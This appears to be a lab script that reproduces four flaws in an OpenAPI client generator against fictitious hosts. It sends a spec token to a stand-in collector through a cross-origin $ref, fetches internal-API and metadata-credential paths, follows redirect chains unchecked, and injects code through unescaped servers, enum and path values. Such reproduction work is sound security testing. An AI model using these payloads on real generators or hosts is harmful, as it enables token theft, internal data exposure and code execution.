#!/usr/bin/env bash
# 修正前の構成で、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 確かめる場所は「受け取った側の記録（仕様書サーバー・外部の受け口役・内部 API 役）」と「生成物」。
# 送信先はすべて閉じた演習網の中の架空のホストで、実在の外部へは送信しない。
# 欠陥が起きなかった（遮断された）ときは、その段で exit 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-26520}"
RUN_ID="rp$(date +%s)${RANDOM}"
export PORT RUN_ID

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 2
  fi
done

echo "=== [0] Waiting for the lab (http://127.0.0.1:${PORT}/__lab/ready) ==="
ready_ok=0
for _ in $(seq 1 60); do
  resp="$(curl -fsS -m 2 "http://127.0.0.1:${PORT}/__lab/ready" 2>/dev/null || true)"
  state="$(printf '%s' "$resp" | python3 -c 'import sys,json
try:
    d = json.load(sys.stdin)
except ValueError:
    print("none"); sys.exit(0)
if not isinstance(d, dict) or d.get("service") != "jusnity-spec-ref-lab":
    print("other")
elif d.get("fixtures") == "spec-ref-v1" and d.get("ready") is True:
    print("ready")
else:
    print("waiting")' 2>/dev/null || echo none)"
  if [[ "$state" == "ready" ]]; then ready_ok=1; break; fi
  if [[ "$state" == "other" ]]; then
    echo "ERROR: 127.0.0.1:${PORT} answered, but it is not this lab (another service on this port?)" >&2
    exit 2
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: lab did not become ready. Run 'docker compose up -d --build' first." >&2
  exit 2
fi
if [[ "$(docker compose exec -T ci node -e 'process.stdout.write("ci-ok")' 2>/dev/null || true)" != "ci-ok" ]]; then
  echo "ERROR: CI runner container (ci) is not running. Run 'docker compose up -d --build' first." >&2
  exit 2
fi
# 生成したクライアント（.mts）を読み込むには、型注釈の除去が既定で有効な Node.js 22.18 以降が要る。
# 古いイメージが手元に残っていると誤判定になるため、先に小さな .mts を読み込めるかを確かめる。
ts_probe='import { writeFileSync } from "node:fs"; const f = "/tmp/lab-ts-probe-" + process.pid + ".mts"; writeFileSync(f, "export const v: string = \"ts-ok\";\n"); process.stdout.write((await import(f)).v);'
if [[ "$(docker compose exec -T ci node --input-type=module -e "$ts_probe" 2>/dev/null || true)" != "ts-ok" ]]; then
  echo "ERROR: the CI runner cannot load TypeScript modules (Node.js 22.18+ is required). Rebuild with 'docker compose build --pull' and start again." >&2
  exit 2
fi
echo "  ready"

python3 - <<'PY'
import base64, hashlib, json, os, subprocess, sys, traceback, urllib.error, urllib.parse, urllib.request

CONSOLE = f"http://127.0.0.1:{os.environ['PORT']}"
RUN = os.environ["RUN_ID"]
SPECS = "http://specs.lab.test:8080"
COLLECTOR = "http://collector.lab.test:8080"
INTRA = "http://intra-api.lab.internal:8080"
META = "http://metadata.lab.internal:8080"


def infra(msg):
    print(f"ERROR: {msg}", file=sys.stderr)
    sys.exit(2)


# 想定外の例外（応答の形の崩れなど）は、判定（exit 1）ではなく検査そのものの失敗（exit 2）として止める。
def _unexpected(exc_type, exc, tb):
    traceback.print_exception(exc_type, exc, tb)
    print(f"ERROR: the check itself stopped on an unexpected error ({exc_type.__name__}); "
          "this is a lab infrastructure problem, not a verdict", file=sys.stderr)
    sys.stdout.flush()
    sys.stderr.flush()
    os._exit(2)


sys.excepthook = _unexpected


def blocked(msg):
    print(f"NOT REPRODUCED (blocked): {msg}")
    sys.exit(1)


def console(method, path, body=None):
    data = json.dumps(body).encode("utf-8") if body is not None else None
    req = urllib.request.Request(CONSOLE + path, data=data, method=method)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, json.loads(r.read().decode("utf-8") or "null")
    except urllib.error.HTTPError as e:
        return e.code, None
    except (urllib.error.URLError, OSError, ValueError) as e:
        infra(f"console {method} {path}: {e}")


def new_token():
    st, b = console("POST", "/__lab/tokens")
    if st != 201 or not isinstance(b, dict) or not str(b.get("token", "")).startswith("labtok_"):
        infra(f"could not issue a demo token (HTTP {st})")
    return b["token"]


def upload(name, doc, private=True):
    st, b = console("PUT", f"/__lab/specs/{name}", {"private": private, "doc": doc})
    if st != 201 or not isinstance(b, dict) or "url" not in b:
        infra(f"could not upload spec {name} (HTTP {st})")
    return b["url"]


def entries(run):
    st, b = console("GET", "/__lab/log?run=" + urllib.parse.quote(run))
    if st != 200 or not isinstance(b, dict) or not isinstance(b.get("entries"), list):
        infra(f"could not read lab logs (HTTP {st})")
    return b["entries"]


JOB_JS = r"""
const { spawnSync } = require("node:child_process");
const fs = require("node:fs");
const a = JSON.parse(process.env.LAB_JOB);
fs.rmSync(a.output, { force: true });
const env = { ...process.env };
delete env.LAB_JOB;
const r = spawnSync(process.execPath, ["/app/bin/gen.mjs", "--url", a.url, "--output", a.output], { cwd: "/app", env, encoding: "utf8", timeout: 90000 });
let output = null;
try { output = fs.readFileSync(a.output, "utf8"); } catch {}
process.stdout.write("__LABJOB__" + JSON.stringify({ rc: r.status, signal: r.signal, stdout: r.stdout, stderr: r.stderr, output }));
"""

CHECK_JS = r"""
import { writeFileSync } from "node:fs";
const src = Buffer.from(process.env.LAB_CHECK_SRC, "base64").toString("utf8");
const file = `/tmp/lab-check-${process.pid}-${Date.now()}.mts`;
writeFileSync(file, src);
const res = { imported: false, error: null, marks_after_import: [], marks_after_calls: [], baseUrl: null, values: {}, calls: {} };
try {
  const mod = await import(file);
  res.imported = true;
  res.marks_after_import = [...(globalThis.__lab_marks || [])];
  for (const [k, v] of Object.entries(mod)) {
    if (v && typeof v === "object" && !Array.isArray(v)) res.values[k] = Object.values(v);
  }
  const c = new mod.ApiClient();
  res.baseUrl = c.baseUrl;
  c.request = async (o) => o;
  for (const call of JSON.parse(process.env.LAB_CHECK_CALLS || "[]")) {
    try {
      const r = await c[call.method](...call.args);
      res.calls[call.method] = r && typeof r.path === "string" ? r.path : null;
    } catch (e) {
      res.calls[call.method] = "ERROR: " + (e && e.message);
    }
  }
  res.marks_after_calls = [...(globalThis.__lab_marks || [])];
} catch (e) {
  res.error = String((e && e.message) || e);
}
process.stdout.write("__LABCHECK__" + JSON.stringify(res));
"""


def job(url, token=None, tag="job"):
    out = f"/tmp/lab-jobs/{RUN}-{tag}.ts"
    cmd = ["docker", "compose", "exec", "-T", "-e", "LAB_JOB=" + json.dumps({"url": url, "output": out})]
    if token is not None:
        cmd += ["-e", f"LAB_SPEC_TOKEN={token}"]
    cmd += ["ci", "node", "-e", JOB_JS]
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=150)
    except subprocess.TimeoutExpired:
        infra("CI job did not finish within 150 seconds (docker compose exec)")
    if "__LABJOB__" not in p.stdout:
        infra(f"CI job did not run (docker compose exec rc={p.returncode}): {p.stderr.strip()[-300:]}")
    try:
        return json.loads(p.stdout.split("__LABJOB__", 1)[1])
    except ValueError as e:
        infra(f"CI job returned an unreadable result: {e}")


def check_module(code, calls):
    src = base64.b64encode(code.encode("utf-8")).decode("ascii")
    cmd = ["docker", "compose", "exec", "-T", "-e", f"LAB_CHECK_SRC={src}", "-e", "LAB_CHECK_CALLS=" + json.dumps(calls),
           "ci", "node", "--input-type=module", "-e", CHECK_JS]
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
    except subprocess.TimeoutExpired:
        # 生成したクライアントの読み込み・呼び出しが終わらないのは、生成物の不具合として扱う（読み込めなかった扱い）。
        return {"imported": False, "error": "the generated client did not finish loading within 120 seconds",
                "marks_after_import": [], "marks_after_calls": [], "baseUrl": None, "values": {}, "calls": {}}
    if "__LABCHECK__" not in p.stdout:
        infra(f"module check did not run (docker compose exec rc={p.returncode}): {p.stderr.strip()[-300:]}")
    try:
        return json.loads(p.stdout.split("__LABCHECK__", 1)[1])
    except ValueError as e:
        infra(f"module check returned an unreadable result: {e}")


def bearer_sha(token):
    return hashlib.sha256(f"Bearer {token}".encode("utf-8")).hexdigest()


def spec_with_refs(title, refs, extra=None):
    doc = {"openapi": "3.0.3", "info": {"title": title, "version": "1.0.0"}, "paths": {},
           "components": {"schemas": {name: {"$ref": ref} for name, ref in refs.items()}}}
    doc.update(extra or {})
    return doc


token = new_token()

print("=== [1] Layer 1: the spec token is sent to a cross-origin $ref (fictitious outside collector) ===")
run = f"{RUN}-l1"
url = upload(f"rp-l1-{RUN}", spec_with_refs("layer1", {"CommonError": f"{COLLECTOR}/schemas/common-error.json?run={run}"}))
r = job(f"{url}?run={run}", token, "l1")
log = entries(run)
if not any(e["role"] == "specs" and e["path"].startswith("/specs/") and e["auth"] == "valid" for e in log):
    infra(f"the spec itself was not fetched with the token (rc={r['rc']}, stderr={str(r['stderr'])[-200:]})")
got = [e for e in log if e["role"] == "collector"]
if not got:
    blocked(f"the generator did not send the cross-origin request to the collector (rc={r['rc']}, stderr={str(r['stderr'])[-200:]})")
if not any(e.get("auth_sha256") == bearer_sha(token) for e in got):
    blocked("the collector did not receive the developer's spec token")
print(f"REPRODUCED Layer 1: collector.lab.test received 'Authorization: Bearer <the spec token>' (sha256 {bearer_sha(token)[:12]}...)")

print("=== [2] Layer 2: $ref to the internal API and the metadata role is fetched ===")
run = f"{RUN}-l2"
url = upload(f"rp-l2-{RUN}", spec_with_refs("layer2", {
    "Internal": f"{INTRA}/schemas/secret.json?run={run}",
    "Meta": f"{META}/meta/v1/credentials?run={run}",
}))
r = job(url, token, "l2")
hosts = {e["host"].split(":")[0] for e in entries(run) if e["role"] == "intra"}
out = r.get("output") or ""
if not {"intra-api.lab.internal", "metadata.lab.internal"} <= hosts or f"INTRA-SECRET-{run}" not in out or "DEMO-INTRA-SECRET" not in out:
    blocked(f"internal destinations were not fetched into the output (intra hosts={sorted(hosts)}, rc={r['rc']})")
print(f"REPRODUCED Layer 2: internal API and metadata role were fetched; the fictitious /app/data/demo_secret.txt text is in the generated client")

print("=== [3] Layer 3: redirects are followed without re-validation ===")
run = f"{RUN}-l3"
hop_url = f"{SPECS}/r?run={run}&to=" + urllib.parse.quote(f"{INTRA}/schemas/secret.json?run={run}", safe="")
url = upload(f"rp-l3-{RUN}", spec_with_refs("layer3", {
    "Moved": hop_url,
    "Chain": f"{SPECS}/hops/12?run={run}",
}))
r = job(url, token, "l3")
intra_hits = [e for e in entries(run) if e["role"] == "intra"]
out = r.get("output") or ""
if not intra_hits or f"INTRA-SECRET-{run}" not in out:
    blocked(f"same-origin redirect to the internal API was not followed (rc={r['rc']})")
if f"HOP-END-{run}" not in out:
    blocked("a chain of 12 redirects was not followed")
print("REPRODUCED Layer 3: a same-origin redirect to intra-api.lab.internal and a 12-hop redirect chain were both followed")

print("=== [4] Layer 4: spec values are written into the generated code without escaping ===")
mark = lambda tag: f'(globalThis.__lab_marks = (globalThis.__lab_marks || []).concat("{tag}-{RUN}"))'
doc = {
    "openapi": "3.0.3",
    "info": {"title": "layer4", "version": "1.0.0"},
    "servers": [{"url": f'http://inventory.lab.test/api"; static __lab_pwn = {mark("base")}; x = "'}],
    "paths": {
        "/files/{fileId}/${" + mark("path") + "}": {
            "get": {"operationId": "getFile", "parameters": [{"name": "fileId", "in": "path", "required": True, "schema": {"type": "string"}}]},
        },
    },
    "components": {"schemas": {"Kind": {"type": "string", "enum": ["plain", f'ok", Pwn: {mark("enum")} && "x']}}},
}
url = upload(f"rp-l4-{RUN}", doc)
r = job(url, token, "l4")
if r["rc"] != 0 or not r.get("output"):
    blocked(f"generation failed for the layer 4 spec (rc={r['rc']}, stderr={str(r['stderr'])[-200:]})")
res = check_module(r["output"], [{"method": "getFile", "args": ["f1"]}])
if not res["imported"]:
    blocked(f"generated module did not load ({res['error']})")
at_import = set(res["marks_after_import"])
after = set(res["marks_after_calls"])
if not {f"base-{RUN}", f"enum-{RUN}"} <= at_import or f"path-{RUN}" not in after:
    blocked(f"injected code did not run (at import={sorted(at_import)}, after call={sorted(after)})")
print("REPRODUCED Layer 4: values from servers[0].url and an enum ran as code when the client was imported; a path string ran as code when the method was called")
print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
